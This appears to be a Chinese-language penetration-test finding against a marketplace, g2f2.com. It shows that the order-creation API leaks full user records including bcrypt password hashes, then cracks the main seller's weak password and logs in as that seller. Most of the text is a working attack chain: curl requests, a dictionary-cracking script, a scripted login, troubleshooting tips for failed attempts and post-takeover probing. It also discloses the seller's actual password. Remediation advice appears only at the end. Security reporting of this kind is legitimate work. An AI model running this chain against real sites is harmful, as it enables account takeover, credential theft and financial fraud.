# g2f2.com 订单创建响应泄露卖家 bcrypt 哈希 → 弱口令破解 → 主卖家账号完全接管

> 合并条目：原 finding 858（泄露面，定级 high，未破解）+ 本次 finding 881（破解并接管，定级 critical）。
> 整条链路现已闭环：任意注册用户 → 一次下单 → 卖家哈希 → 48 秒破解 → role=SELLER 会话。

## 一、一句话结论

`POST /api/orders` 的 201 响应里 `order.buyer` 与 `order.seller` 是**未裁剪的完整 User 实体**，
直接带出 `password`（bcrypt `$2a$12$...`）、`email`、`walletBalance`、`role` 等字段；
而同一订单的 `GET /api/orders/{id}` 只返回 `id/name/username/image/rating/reviewCount`
⇒ 这是**创建分支独有的序列化缺陷**，可用 differential 对照精确定性。
卖家为平台唯一主卖家（全站 listing 同一 sellerId），其口令是弱口令 `seller123`，
**48.7 秒**离线破解后在线登录成功，取得 `role=SELLER` 会话 ⇒ 平台卖家面完全接管。

## 二、前置条件

1. 任意已注册普通账号（USER 角色）——站点注册开放、无验证码。
2. 一个真实存在的 `listingId`（从公开 `/api/listings` 取，**无需真实付款**）。
3. 会话 Cookie：`__Secure-next-auth.session-token`。
4. 本地 bcrypt 计算能力（python `bcrypt` 或 `credential strength check -m 3200` / john）。

## 三、复现

### 3.1 泄露（前置）
```bash
BASE=https://<target>; JAR=jar.txt      # jar.txt 是普通用户会话
# 0) 基线：未登录 POST → 401；B 会话读 A 的单 → 403（排除"订单域整体无鉴权"的误判）
curl -sk --noproxy '*' -o /dev/null -w '[anon %{http_code}]\n' -X POST "$BASE/api/orders" \
  -H 'Content-Type: application/json' -d '{"items":[{"listingId":"<id>","quantity":1,"price":2.99}],"total":2.99}'

# 1) 取真实 listingId
curl -sk --noproxy '*' "$BASE/api/listings" | head -c 600

# 2) 命中：创建订单，看响应里的 buyer/seller 是否带 password
curl -sk --noproxy '*' -b "$JAR" -H 'Content-Type: application/json' \
  -X POST "$BASE/api/orders" \
  -d '{"items":[{"listingId":"<listingId>","quantity":1,"price":2.99}],"paymentMethod":"<任意合法枚举>","total":2.99}' \
  -o order_create.json -w '[create %{http_code} %{size_download}]\n'
grep -o '"buyer":{[^}]*}'  order_create.json | head -c 800
grep -o '"seller":{[^}]*}' order_create.json | head -c 800

# 3) differential 对照：同一订单 GET 读，应无 password
OID=$(python3 -c "import json;print(json.load(open('order_create.json'))['order']['id'])")
curl -sk --noproxy '*' -b "$JAR" "$BASE/api/orders/$OID" | head -c 800
```

泄露字段清单（实测形态）：
- `buyer`：`id / email / username / password($2a$12$) / role(USER) / walletBalance`
- `seller`：`id / email / username / password($2a$12$) / role(SELLER) / totalSales /
  totalEarnings / walletBalance / isVerified / isBanned`

### 3.2 破解（离线，48.7 秒）
```bash
python3 - <<'PY'
import bcrypt
h=open('seller.hash','rb').read().strip()   # 从 3.1 响应里取出 seller.password
for cand in open('tier1_curated.txt','rb'):
    c=cand.strip()
    if c and bcrypt.checkpw(c,h):
        print('FOUND:',c.decode()); break
PY
# 实测：python bcrypt 5.0.0，16 进程池 30.5 H/s，字典 2102 条 → FOUND: seller123，elapsed 48.7s
# 等价：credential strength check -m 3200 seller.hash <wordlist> -O -w 3
# 等价：john --format=bcrypt --wordlist=<wordlist> seller.hash
```
**必做阳性对照**：先用自己账号的哈希（已知口令）验证管线：
`bcrypt.checkpw(b'<own_pass>', own_hash) == True`，否则破解结论不可信。
若无 hashcat/john，纯 python 也够——2100 条字典 50 秒内可跑完。

### 3.3 在线登录（2 个请求）
```bash
CSRF=$(curl -sk --noproxy '*' -c login.txt "$BASE/api/auth/csrf" \
       | python3 -c 'import sys,json;print(json.load(sys.stdin)["csrfToken"])')
curl -sk --noproxy '*' -b login.txt -c login.txt -X POST "$BASE/api/auth/callback/credentials" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode "email=<seller_email>" \
  --data-urlencode "password=<cracked>" \
  --data-urlencode "callbackUrl=$BASE/" --data-urlencode "json=true"
# → 200 {"url":"https://<target>/"} + Set-Cookie: next-auth.session-token
curl -sk --noproxy '*' -b login.txt "$BASE/api/auth/session"
# → {"user":{"email":"<seller_email>","id":"...","username":"proseller","role":"SELLER"},"expires":"..."}
```

### 3.4 接管后的可见面
```bash
curl -sk --noproxy '*' -b login.txt "$BASE/api/users/me"
# → 200 role=SELLER, walletBalance=1780.63, totalSales=178, totalEarnings=4879.63, isVerified=true
curl -sk --noproxy '*' -b login.txt "$BASE/api/orders"
# → 200 全站订单列表（20 条/页），buyer 已裁剪为 id/name/username/image
curl -sk --noproxy '*' -b login.txt "$BASE/api/orders/{orderId}"
# → 200 含 items[].deliveryData 字段位
```

## 四、判据

| 观测 | 含义 |
|---|---|
| POST 201 且 `seller.password` 匹配 `^\$2[aby]\$\d{2}\$[./A-Za-z0-9]{53}$` | 哈希泄露成立 |
| 同 `order.id` 的 GET **不含** `password` 键 | 创建分支独有缺陷（differential 对照成立） |
| `bcrypt.checkpw(<candidate>, hash)` 返回 True | 口令即为 candidate |
| 登录 200 + 下发 session-token + `/api/auth/session` role=SELLER | 账号接管成立 |
| `/api/users/me` 的 walletBalance/totalEarnings 与泄露值一致 | 接管的是同一真实账号 |

## 五、失败时的常见原因

1. 201 但响应里没有 `password` 键 → 站点已加序列化裁剪（`select`/DTO 白名单），结论不成立；
   也可能前端走了另一个创建路径（如 `/api/checkout`），需重新定位真正落单端点。
2. 401 `Unauthorized` / 302 到登录页 → Cookie 未带上或 NextAuth 会话过期；
   Cookie 名带 `__Secure-` 前缀，必须走 https。
3. 400 参数错误 → `items[].price` / `total` / `paymentMethod` 与 listing 不匹配；
   先 GET `/api/listings` 抄一条真实的 sku/price/paymentMethod 组合。
4. 409/库存不足 → 换一个 listing；创建订单**不需要真实支付**，别去走支付流程。
5. 只有 `buyer.password` 没有 `seller.password` → 该实现只对关联对象一侧裁剪不彻底。
6. 破解迟迟不命中 → ① 先做阳性对照确认管线；② 字典太小（本案例 2102 条就命中，
   因为口令是平台主题词派生的 `seller123`）；③ cost=12 单卡 ~0.2-0.4s，多进程/GPU 提速。
7. 登录 302 / CSRF 错误 → 没有先 GET `/api/auth/csrf`。

## 六、接管边界（如实记录）

- `GET /api/orders/{id}/delivery` 对卖家 → 403 `{"error":"Forbidden"}`；
- 卖家 `PATCH status=COMPLETED` → 403 `{"error":"Only buyer can complete the order"}`；
- `POST /api/orders/{id}/delivery` → 405；
- `/api/seller`、`/api/seller/{orders,listings,stats,dashboard,earnings,payouts,orders/export}`
  → 全部 404，该站**无独立 /api/seller/\* 路由面**。
- 卖家 `GET /api/orders` 首页 20 条可能全是自己/测试单（`items[].deliveryData=null`），
  真实历史单需加 `?status=COMPLETED` 或 `page/limit/take` 参数翻页重取。

## 七、修复建议

1. 订单创建响应用显式 DTO（白名单字段），禁止直接序列化 ORM 实体。
2. 模型层对 `password` 加 `select: false`，并禁止在 `include` 关联时被带出。
3. 统一所有返回用户引用的位置（创建/读取/列表）走同一序列化器，避免分支漂移。
4. 卖家口令强制强度策略（本案例 `seller123`）+ 登录失败锁定。